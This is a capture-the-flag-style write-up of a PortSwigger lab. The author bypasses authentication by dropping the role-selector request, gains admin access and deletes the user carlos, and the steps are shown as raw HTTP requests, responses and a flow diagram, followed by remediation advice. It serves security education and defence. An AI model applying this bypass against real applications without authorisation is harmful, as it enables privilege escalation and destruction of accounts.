# Authentication Bypass via Flawed State Machine

**Difficulty:** Practitioner  
**Category:** Business Logic Vulnerabilities / Authentication  
**Platform:** PortSwigger Web Security Academy  
**Status:** Solved

## 1. Vulnerability Overview

This lab demonstrates an authentication bypass caused by a flawed state machine in the login process.

The application assumes that users will follow the expected sequence of authentication steps. However, it does not properly enforce the required state transitions.

After successfully submitting valid credentials, the application redirects the user to a role-selection endpoint. By intercepting and dropping the request to this endpoint, it is possible to skip the role-selection stage and reach the homepage with administrator privileges.

The objective was to exploit this behavior, access the admin interface, and delete the user `carlos`.

## 2. Initial Reconnaissance

First, I attempted to access the admin interface directly using a normal authenticated user session.

**Request:**

```http
GET /admin HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=USER_SESSION
```

**Response:**

```http
HTTP/1.1 401 Unauthorized
```

The response displayed:

```text
Admin interface only available if logged in as an administrator
```

This confirmed that a normal user could not access the admin interface.

## 3. Authentication Workflow Analysis

I logged in using the provided credentials:

```text
Username: wiener
Password: peter
```

After successful authentication, the application redirected me to:

```http
GET /role-selector HTTP/1.1
```

The server returned a role-selection form:

```html
<form class=login-form method=POST>
    <p>Please select a role</p>
    <select name=role>
        <option value='user'>User</option>
        <option value='content-author'>Content author</option>
    </select>
    <input required type="hidden" name="csrf" value="CSRF_TOKEN">
    <button class=button type=submit>Select</button>
</form>
```

This revealed an additional authentication workflow step where the user was expected to select a role.

### Normal workflow

After selecting `user`, the browser submitted:

```http
POST /role-selector HTTP/1.1
Content-Type: application/x-www-form-urlencoded

role=user&csrf=CSRF_TOKEN
```

The server responded:

```http
HTTP/1.1 302 Found
Location: /
```

The browser then followed the redirect and loaded the homepage.

## 4. Exploitation: Skipping the Role Selection Step

The key observation was that the application relied on the expected sequence of authentication events without properly enforcing the required workflow state.

I repeated the login process and enabled Burp Suite Proxy Intercept.

After submitting valid credentials, Burp intercepted the following request:

```http
GET /role-selector HTTP/1.1
Host: LAB-ID.web-security-academy.net
```

Instead of forwarding this request, I dropped it.

This prevented the role-selection endpoint from being reached.

### Important browser behavior

After dropping the request, the browser's address bar still displayed:

```text
/role-selector
```

This happened because the browser had already initiated navigation to that URL, even though the request was dropped before reaching the server.

Refreshing the page would simply attempt to request `/role-selector` again.

Therefore, I manually navigated to the application root:

```text
https://LAB-ID.web-security-academy.net/
```

The homepage loaded successfully.

## 5. Admin Access Verification

Next, I requested the admin interface:

```http
GET /admin HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_ID
```

**Response:**

```http
HTTP/1.1 200 OK
```

Unlike the initial attempt, the application now granted access to the admin interface.

The response contained the following navigation links:

```html
<a href="/admin">Admin panel</a>
<a href="/my-account?id=administrator">My account</a>
```

The admin interface also displayed the user list:

```text
wiener - Delete
carlos - Delete
```

This confirmed that skipping the role-selection stage had resulted in administrator-level access.

## 6. Exploitation: Deleting the User Carlos

After gaining access to the admin interface, I identified the delete functionality.

The application provided the following link:

```text
/admin/delete?username=carlos
```

I accessed it.

**Request:**

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=SESSION_ID
```

**Response:**

```http
HTTP/1.1 302 Found
Location: /admin
```

The browser followed the redirect and loaded the admin interface again.

The subsequent response returned:

```http
HTTP/1.1 200 OK
```

The response displayed:

```text
User deleted successfully!
```

The user list now contained only:

```text
wiener - Delete
```

The `carlos` account was successfully deleted.

**Lab Status: Solved**

## 7. Attack Flow

```text
Access /admin as normal user
          |
          v
    401 Unauthorized
          |
          v
   Login as wiener
          |
          v
   GET /role-selector
          |
          v
   Drop the request
          |
          v
   Manually visit homepage
          |
          v
      GET /admin
          |
          v
   200 OK - Admin Access
          |
          v
 Delete /admin/delete?username=carlos
          |
          v
   User deleted successfully
```

## 8. Root Cause

The root cause was improper enforcement of the authentication workflow's state transitions.

The application expected users to complete the role-selection step before accessing the application.

However, it failed to securely validate the authentication state when this intermediate step was skipped.

As a result, bypassing the expected workflow allowed access to an administrator-level session.

The exact internal implementation is not visible from the HTTP evidence, but the observed behavior confirms that the application failed to enforce the required sequence.

## 9. Security Impact

In a real application, this type of vulnerability could lead to:

- Authentication workflow bypass.
- Unauthorized privilege escalation.
- Administrative interface exposure.
- Unauthorized user management.
- Account deletion or modification.
- Potential compromise of privileged application functionality.

The actual impact depends on which administrative actions are available to the attacker.

## 10. Remediation

**1. Enforce server-side workflow validation**

Every authentication step must be validated on the server. Users must not be able to skip mandatory workflow stages.

**2. Implement explicit authentication states**

Use a secure state-management mechanism to track the user's authentication progress. Reject requests that do not follow valid state transitions.

**3. Apply least-privilege defaults**

Never assign administrator privileges as a fallback when a role-selection or authentication step is incomplete. Use an explicitly authorized, least-privileged role.

**4. Enforce authorization independently**

Every privileged endpoint must verify the user's actual server-side permissions before executing an operation.

**5. Fail securely**

Missing, invalid, or unexpected workflow states should result in rejection rather than granting access.

## 11. Real-World Testing Considerations

During real-world penetration testing, the role-selection endpoint might not be obvious. The same principle applies to multi-step authentication and account workflows.

Useful testing approaches include:

- Identify every redirect and intermediate endpoint after authentication.
- Observe session-cookie changes throughout the workflow.
- Check whether mandatory workflow steps can be skipped.
- Attempt to access subsequent endpoints without completing previous steps.
- Compare application behavior between the expected workflow and modified request sequences.
- Verify actual privileges by accessing protected resources and testing authorized actions.

**Important:** Do not assume that a successful login means the authentication workflow is complete. Also, do not assume that an application enforces each intermediate state correctly.

## 12. Key Learning Points

1. Authentication is not always a single login request; it can involve multiple state transitions.
2. Intermediate authentication endpoints are important attack surfaces.
3. Dropping a request can reveal flaws in applications that rely on a specific workflow sequence.
4. Session behavior should be examined throughout the entire authentication process.
5. Successful access to a protected resource is stronger evidence than simply observing a changed UI.
6. Authentication and authorization must be enforced independently on the server side.

**Final Takeaway:**

A secure authentication workflow must never trust that users will follow the intended sequence of events. Every state transition must be explicitly validated and unauthorized transitions must be rejected.
